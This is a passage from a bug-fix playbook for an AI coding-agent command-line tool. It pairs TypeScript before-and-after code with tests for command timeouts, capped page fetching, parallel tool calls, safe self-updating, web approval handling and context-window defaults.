    if (signal?.aborted) onAbort(); else signal?.addEventListener("abort", onAbort, { once: true });

    child.on("error", (e) => { err.push(String(e.message)); finish(127); });
    // 'exit' fires when the shell ends; give the pipes a moment to drain, then stop waiting (background children keep them open)
    child.on("exit", (code, sig) => { const c = code ?? (sig ? 128 : 1); setTimeout(() => finish(c), 150).unref(); });
    child.on("close", (code, sig) => finish(code ?? (sig ? 128 : 1)));
  });
}
```

`run_command` tool (needs `ctx.signal`, set in `agent.ts`: `ctx = { ..., signal: opts.signal }`):

```ts
    async execute(args: any, ctx: ToolContext): Promise<ToolResult> {
      if (ctx.approve && !(await ctx.approve(args.command))) return { ok: false, output: "Command denied by user" };
      const timeout = Math.min(Math.max(Number(args.timeout_ms) || 120_000, 1000), 600_000);
      const r = await runShell(String(args.command), ctx.cwd, timeout, ctx.signal);
      const notes = [r.timedOut ? `[timed out after ${Math.round(timeout / 1000)}s and killed]` : "", r.cancelled ? "[cancelled]" : ""].filter(Boolean).join("\n");
      return {
        ok: r.code === 0 && !r.timedOut && !r.cancelled,
        output: `$ ${args.command}\n${r.stdout}${r.stderr ? "\n[stderr]\n" + r.stderr : ""}\n${notes ? notes + "\n" : ""}[exit ${r.code}]`,
      };
    },
```

**Verify:** `tests/perf.test.ts` (stdin closed, background child, 20 MB output bounded, exit codes, timeout kills the tree, Ctrl+C aborts).

---

## 13. `web_fetch` stalled on huge pages

**Files:** `src/tools/fast.ts`, `src/tools/index.ts`

**Problem.** A 60 MB page hit the 20 s timeout and returned an error; memory use was unbounded.

**Why.** `await res.text()` reads the whole body. Stream it and stop at a byte cap.

**Before (buggy):**

```ts
        let text = await res.text();
```

**Fix:**

```ts
export async function readBodyCapped(res: Response, maxBytes: number): Promise<{ text: string; truncated: boolean }> {
  if (!res.body) return { text: await res.text(), truncated: false };
  const reader = res.body.getReader();
  const parts: Buffer[] = [];
  let total = 0, truncated = false;
  for (;;) {
    const { done, value } = await reader.read();
    if (done) break;
    parts.push(Buffer.from(value));
    total += value.byteLength;
    if (total >= maxBytes) { truncated = true; await reader.cancel().catch(() => {}); break; }
  }
  return { text: Buffer.concat(parts).subarray(0, maxBytes).toString("utf8"), truncated };
}
```

In the tool:

```ts
        const body = await readBodyCapped(res, 2_000_000);
        const note = body.truncated ? "\n…[page larger than 2 MB; only the beginning was read]" : "";
```

**Verify:** A `web_fetch` of a 60 MB stream now returns in about 2 s (see the benchmark script `brosai-bench.ts` if you kept it).

---

## 14. Read-only tool calls ran one at a time

**Files:** `src/agent.ts`

**Problem.** When the model asked for 4 `web_fetch`/`read_file`/`grep` calls in one turn, they ran sequentially (4 x 300 ms = 1.2 s instead of 0.3 s).

**Why.** A plain `for` loop. Fix: group consecutive calls that cannot change state (and never prompt) and run each group with `Promise.all`; mutating calls keep strict order; results are appended in the model's original order.

**Fix:**

```ts
const PARALLEL_SAFE = new Set(["read_file", "glob", "grep", "list_dir", "web_fetch"]);

/** True when a call cannot change workspace state and never prompts, so it may run alongside its neighbours. */
function parallelSafe(tc: { name: string; arguments: string }): boolean {
  if (PARALLEL_SAFE.has(tc.name)) return true;
  if (tc.name === "spawn_agent") { try { return JSON.parse(tc.arguments || "{}").read_only === true; } catch { return false; } }
  return false;
}
```

The batch loop is shown in section 4 (the same loop also handles cancellation).

**Verify:** `tests/perf.test.ts` (`fetch,fetch | write | fetch,fetch -> two concurrent batches`, order preserved).

---

## 15. Merge mishap: patched tools file in the wrong folder

**Files:** `src/tools/index.ts` vs `src/index.ts`

**Problem.** After applying patches the tree had the *old* `src/tools/index.ts` and a stray copy of the new one at `src/index.ts` (which imports `./fast.ts` and therefore cannot load). Every tool fix was silently inactive: 4 bug-fix checks and 16 performance checks failed.

**Why.** File copied to the wrong directory. Nothing imports `src/index.ts`, so nothing failed loudly.

**Fix:**

```bash
# detect
test -e src/index.ts && echo 'STRAY src/index.ts'
grep -n 'fast.ts' src/tools/index.ts || echo 'tools/index.ts does not use fast.ts'
# repair (only if the stray file is the newer, patched one)
mv src/index.ts src/tools/index.ts
bash skills/brosai-fix-playbook/check.sh
```

**Verify:** `bash skills/brosai-fix-playbook/check.sh` (reports every missing fix), then `run-tests.sh`.

---

## 16. `brosai update` overwrote the source file

**Files:** `src/update.ts`

**Problem.** Running `brosai update` from source (`node src/cli.ts update`) replaced `cli.ts` with a downloaded Linux binary. On macOS it would also fetch the Linux asset.

**Why.** The target was `process.argv[1]`, which is the *script* under node/bun, not the executable.

**Before (buggy):**

```ts
  const { resolve } = await import("node:path");
  const target = resolve(process.argv[1] ?? "brosai");
  if (process.platform === "win32") {
    // Can't overwrite a running exe; write sibling and tell user to swap.
    const tmp = target + ".new";
    writeFileSync(tmp, buf);
    return `downloaded v${tag} to ${tmp} — close brosai and rename it to brosai.exe`;
  }
  const tmp = target + ".new";
  writeFileSync(tmp, buf, { mode: 0o755 });
  chmodSync(tmp, 0o755);
  try { renameSync(tmp, target); }
  catch {
    writeFileSync(target, buf, { mode: 0o755 });
  }
  return `updated to v${tag}`;
```

**Fix:**

```ts
/**
 * The file `brosai update` may replace: only a compiled brosai binary.
 * Running from source (node/bun + cli.ts) must never be overwritten (argv[1] is the source file there).
 */
export function updateTarget(execPath: string = process.execPath): string | null {
  const base = execPath.split(/[\\/]/).pop()!.toLowerCase().replace(/\.exe$/, "");
  if (base === "node" || base === "bun" || base === "nodejs") return null;
  return execPath;
}

/** Download and install the latest release binary over the running executable. */
export async function selfUpdate(): Promise<string> {
  const target = updateTarget();
  if (!target) return "running from source - update with: git pull   (or reinstall the release binary)";
  if (process.platform === "darwin") return "no prebuilt macOS binary is published; update from source with: git pull";
```

The install step uses `renameSync(tmp, target)` (atomic) with no non-atomic fallback.

**Verify:** `tests/fixes.test.ts` (`update from source: refuses and leaves cli.ts intact`, `update as compiled binary: replaces it atomically`).

---

## 17. Web approvals: every command prompted, and IDs were reused

**Files:** `src/web.ts`, `src/cli.ts`

**Problem.** In `brosai web` even `ls` and `git status` needed a click, and `--yes`/allowlist were ignored. Approval ids restarted at 1 whenever the queue emptied, so a late click on an old card could approve a *different*, newer command.

**Why.** `makeWebApprover` queued everything and derived ids from `Math.max(queue)+1`.

**Before (buggy):**

```ts
/** Approver that queues requests for the web UI instead of prompting on a TTY. */
export function makeWebApprover(approvals: WebApproval[], state: { all: boolean }) {
  return (cmd: string) =>
    new Promise<{ ok: boolean; all?: boolean }>((resolve) => {
      if (state.all) return resolve({ ok: true, all: true });
      const id = approvals.length ? Math.max(...approvals.map((a) => a.id)) + 1 : 1;
      approvals.push({
        id,
        cmd,
        resolve: (ok, all) => {
          if (all) state.all = true;
          resolve({ ok, all });
        },
      });
    }).then((r) => r.ok);
}
```

**Fix:**

```ts
/** Approver that queues requests for the web UI instead of prompting on a TTY. */
export function makeWebApprover(approvals: WebApproval[], state: { all: boolean }, autoApprove?: (cmd: string) => boolean) {
  let nextId = 1; // monotonic: a stale click on an old id can never approve a newer command
  return (cmd: string) =>
    new Promise<{ ok: boolean; all?: boolean }>((resolve) => {
      if (state.all || autoApprove?.(cmd)) return resolve({ ok: true, all: !!state.all });
      const id = nextId++;
      approvals.push({
        id,
        cmd,
        resolve: (ok, all) => {
          if (all) state.all = true;
          resolve({ ok, all });
        },
      });
    }).then((r) => r.ok);
}
```

Wiring in `cli.ts`:

```ts
    opts.approveFn = makeWebApprover(approvals, { all: false }, (cmd) => opts.yes || isReadOnlyCommand(cmd) || isAllowlisted(cmd));
```

**Verify:** `tests/fixes.test.ts` (`web approver auto-approves read-only commands`, `ids are monotonic`).

---

## 18. Web: concurrent turns and a hang after cancelling an approval

**Files:** `src/web.ts`

**Problem.** Two simultaneous messages ran two turns on the same session and interleaved the history. Closing the browser tab (or Stop) while a command awaited approval left the agent waiting forever, and the approval card stayed in the queue.

**Why.** No single-turn guard, and the pending approval promise was never settled on abort.

**Fix:**

```ts
  // One agent turn at a time: concurrent turns would interleave writes to the shared session history.
  let busy = false;
  const denyAllApprovals = () => { for (const a of approvals.splice(0)) a.resolve(false); };
```

Message endpoint:

```ts
        if (busy) {
          if (!stream) return json(409, { reply: "", error: "Agent is busy with another request" });
          res.writeHead(200, { "content-type": "text/event-stream; charset=utf-8", "cache-control": "no-cache" });
          res.write(`event: error\ndata: ${JSON.stringify({ error: "Agent is busy with another request" })}\n\n`);
          res.end();
          return;
        }
        if (stream) {
          const ac = new AbortController();
          // A cancelled/closed stream must also release any approval the agent is waiting on, or the turn hangs forever.
          ac.signal.addEventListener("abort", denyAllApprovals, { once: true });
          res.on("close", () => { if (!res.writableFinished) ac.abort(); });
```

`busy = true` is set before `await opts.onMessage(...)` and `busy = false` in `finally` (stream and plain paths). `/api/undo` and `/api/session` return 409 while busy.

**Verify:** `tests/fixes.test.ts` (busy rejection in SSE and plain mode, 409 on session reset, cancel denies the pending approval and the server recovers).

---

## 19. `brosai doctor` always took 2.5 s and could drop the update result

**Files:** `src/doctor.ts`

**Problem.** A fixed `await sleep(2500)` ran every time; if the update check took longer, its line was pushed after the report had printed. Measured 2.74 s; now 0.26 s.

**Why.** Fire-and-forget promise plus an unconditional sleep. A first attempt (`Promise.race` with `setTimeout`) *still* took 2.7 s because the un-cleared timer kept the process alive: always `clearTimeout` the losing timer.

**Before (buggy):**

```ts
  void pendingUpdate().then((u) => {
    if (u) warn("update", `v${u} available — run 'brosai update'`);
    else ok("update", "up to date");
  });
```
```ts
  // let the async update check land
  await new Promise((r) => setTimeout(r, 2500));
```

**Fix:**

```ts
let updateCheck: Promise<void> = Promise.resolve();
  updateCheck = pendingUpdate().then((u) => {
```
```ts
  let waitTimer: ReturnType<typeof setTimeout> | undefined;
  await Promise.race([updateCheck, new Promise((r) => { waitTimer = setTimeout(r, 2500); })]);
  clearTimeout(waitTimer); // a dangling timer would keep the process alive for the full 2.5s
```

**Verify:** `time node src/cli.ts doctor` with a cached update check: well under 0.5 s.

---

## 20. Compaction threshold hard-coded to 32k

**Files:** `src/cli.ts`

**Problem.** On 200k-token models the agent compacted (summarised and dropped history) far too early.

**Why.** `contextWindow` defaulted to 32768 for every model. It is now guessed per model family; `--context-window` and `BROSAI_CONTEXT_WINDOW` still win.

**Before (buggy):**

```ts
  const opts: CliOpts = { cwd: process.cwd(), yes: false, json: false, maxSteps: 100, noCheckpoint: false, mode: "act", contextWindow: Number(process.env.BROSAI_CONTEXT_WINDOW) || 32768, raw: false };
```

**Fix:**

```ts
/** Compaction threshold input. Conservative defaults per model family; override with --context-window / BROSAI_CONTEXT_WINDOW. */
function guessContextWindow(providerId: string, model: string): number {
  const m = model.toLowerCase();
  if (/claude/.test(m) || providerId === "anthropic") return 200_000;
  if (/gpt-4o|gpt-4\.1|gpt-5|\bo[134]\b|gemini/.test(m)) return 128_000;
  if (/deepseek/.test(m)) return 64_000;
  return 32_768; // local/unknown models (ollama etc.) keep the safe default
}
```

```ts
  if (!process.env.BROSAI_CONTEXT_WINDOW && !argv.includes("--context-window")) opts.contextWindow = guessContextWindow(provider.def.id, provider.model);
```

**Verify:** `tests/fixes.test.ts` (`context window: claude 200k, gpt-5 128k, deepseek 64k, local 32k`).

---

## 21. Telegram bot answered "busy" to a fast follow-up

**Files:** `src/telegram.ts`

**Problem.** Right after the bot's final reply, a quick next message could be rejected with "A task is running" even though the task had finished.

**Why.** `running = null` was cleared in `finally`, i.e. *after* the reply had been sent. Go idle first, then reply.

**Before (buggy):**

```ts
      if (ac.signal.aborted) await reply("Cancelled.");
      else await reply(`${out || "(no output)"}\n\n— ${session.steps - stepsBefore} steps · est ${formatCost(session.costUsd)}`);
```

**Fix:**

```ts
      clearInterval(typing); running = null; // idle BEFORE the reply goes out: a fast follow-up must not be told "busy"
```

The same two lines (`clearInterval(typing); running = null;`) precede the error reply in the `catch` branch.

**Verify:** `tests/telegram.test.ts` under CPU load (the test also waits for each turn's footer before sending the next prompt).
